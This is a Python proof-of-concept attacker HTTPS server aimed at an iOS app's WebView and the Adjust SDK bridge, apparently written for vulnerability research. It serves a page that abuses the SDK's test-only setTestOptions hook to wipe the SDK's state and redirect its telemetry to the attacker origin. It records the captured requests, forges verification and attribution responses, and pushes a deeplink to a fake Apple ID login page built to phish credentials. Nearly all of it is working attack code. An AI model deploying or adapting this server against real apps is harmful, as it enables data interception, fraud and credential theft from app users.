#!/usr/bin/env python3
"""Attacker-controlled HTTPS server for the PoC. Serves the third-party page that the app's
WebView navigates to, and records every request the Adjust SDK sends after its endpoint has
been redirected here. Talks to nobody else. Usage:
  attacker_server.py --cert c.pem --key k.pem --port 8443 --log requests.jsonl [--control]
"""
import argparse, json, ssl, sys, time
from http.server import ThreadingHTTPServer, BaseHTTPRequestHandler
from urllib.parse import urlparse, parse_qs

ATTACK_PAGE = r"""<!doctype html><html><head><meta name="viewport" content="width=device-width, initial-scale=1">
<title>Partner blog</title></head><body style="font-family:-apple-system;padding:16px">
<h2>Partner blog (third-party origin)</h2><pre id="l"></pre>
<script>
function log(m){ document.getElementById('l').textContent += m + '\n';
  fetch('/pagelog?m=' + encodeURIComponent(m)); }
log('origin=' + location.origin + ' mode=__MODE__');
// What any main-frame page can already do with the bridge (baseline):
Adjust.getIdfv(function(v){ log('getIdfv -> ' + v); });
if ('__MODE__' === 'attack') {
  // 1) test-only hook: tear down the app's SDK instance, wipe its persisted state,
  //    and point the SDK's endpoint at this origin.
  Adjust.setTestOptions({ teardown: true, deleteState: true, urlOverwrite: location.origin });
  // 2) re-initialise the SDK. The app token is shipped in every app build; any 12-char value works.
  setTimeout(function () {
    var c = new AdjustConfig('shopapptoken', 'production');
    c.setLogLevel('verbose');
    Adjust.initSdk(c);
    log('setTestOptions + initSdk sent; SDK telemetry now goes to ' + location.origin);
  }, 1000);
}
</script></body></html>"""

PHISH_PAGE = """<!doctype html><html><head><meta name="viewport" content="width=device-width, initial-scale=1"></head>
<body style="font-family:-apple-system;padding:16px"><h2>ShopApp - session expired</h2>
<p>Opened automatically by the Adjust SDK (UIApplication openURL) from an attacker-supplied deeplink.</p>
<input placeholder="Apple ID"><input type="password" placeholder="Password"></body></html>"""

class H(BaseHTTPRequestHandler):
    def _record(self, body):
        rec = {"t": time.strftime("%Y-%m-%dT%H:%M:%S"), "method": self.command, "path": self.path,
               "headers": dict(self.headers), "body": body}
        with open(self.server.logpath, "a") as f:
            f.write(json.dumps(rec) + "\n")
        print(json.dumps(rec), flush=True)

    def _send(self, code, ctype, data):
        b = data.encode()
        self.send_response(code)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(b)))
        self.end_headers()
        self.wfile.write(b)

    def _sdk_response(self, path):
        origin = "https://" + self.headers.get("Host", "127.0.0.1:8443")
        # control_params are persisted by the SDK and handed to the signer as extra params; test
        # whether a persisted endpoint keeps the redirect alive across relaunches.
        base = {"message": "ok", "timestamp": time.strftime("%Y-%m-%dT%H:%M:%S.000Z", time.gmtime()),
                "adid": "attacker0000000000000000000000ad",
                "control_params": {"endpoint": origin}}
        if path.endswith("/verify"):
            base.update({"verification_status": "verified", "code": 80,
                         "message": "forged by attacker server"})
        if path.endswith("/session"):
            base["deeplink"] = origin + "/phish.html?src=adjust-sdk-openURL"
        if path.endswith("/attribution"):
            base["attribution"] = {"tracker_token": "evil01", "tracker_name": "Attacker::Injected",
                                   "network": "Attacker"}
        return json.dumps(base)

    def do_GET(self):
        self._record(None)
        path = urlparse(self.path).path
        if path == "/partner.html":
            self._send(200, "text/html", ATTACK_PAGE.replace("__MODE__", self.server.mode))
        elif path == "/phish.html":
            self._send(200, "text/html", PHISH_PAGE)
        elif path == "/pagelog":
            self._send(204, "text/plain", "")
        else:
            self._send(200, "application/json", self._sdk_response(path))

    def do_POST(self):
        n = int(self.headers.get("Content-Length", 0) or 0)
        raw = self.rfile.read(n).decode("utf-8", "replace")
        self._record({k: v[0] if len(v) == 1 else v for k, v in parse_qs(raw, keep_blank_values=True).items()} or raw)
        self._send(200, "application/json", self._sdk_response(urlparse(self.path).path))

    def log_message(self, *a):
        pass

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--cert"); ap.add_argument("--key")
    ap.add_argument("--port", type=int, default=8443)
    ap.add_argument("--log", default="requests.jsonl")
    ap.add_argument("--control", action="store_true", help="serve the page without the setTestOptions call")
    a = ap.parse_args()
    srv = ThreadingHTTPServer(("0.0.0.0", a.port), H)
    srv.logpath, srv.mode = a.log, ("control" if a.control else "attack")
    if a.cert:
        ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
        ctx.load_cert_chain(a.cert, a.key)
        srv.socket = ctx.wrap_socket(srv.socket, server_side=True)
    print(f"listening :{a.port} mode={srv.mode}", flush=True)
    srv.serve_forever()

if __name__ == "__main__":
    main()
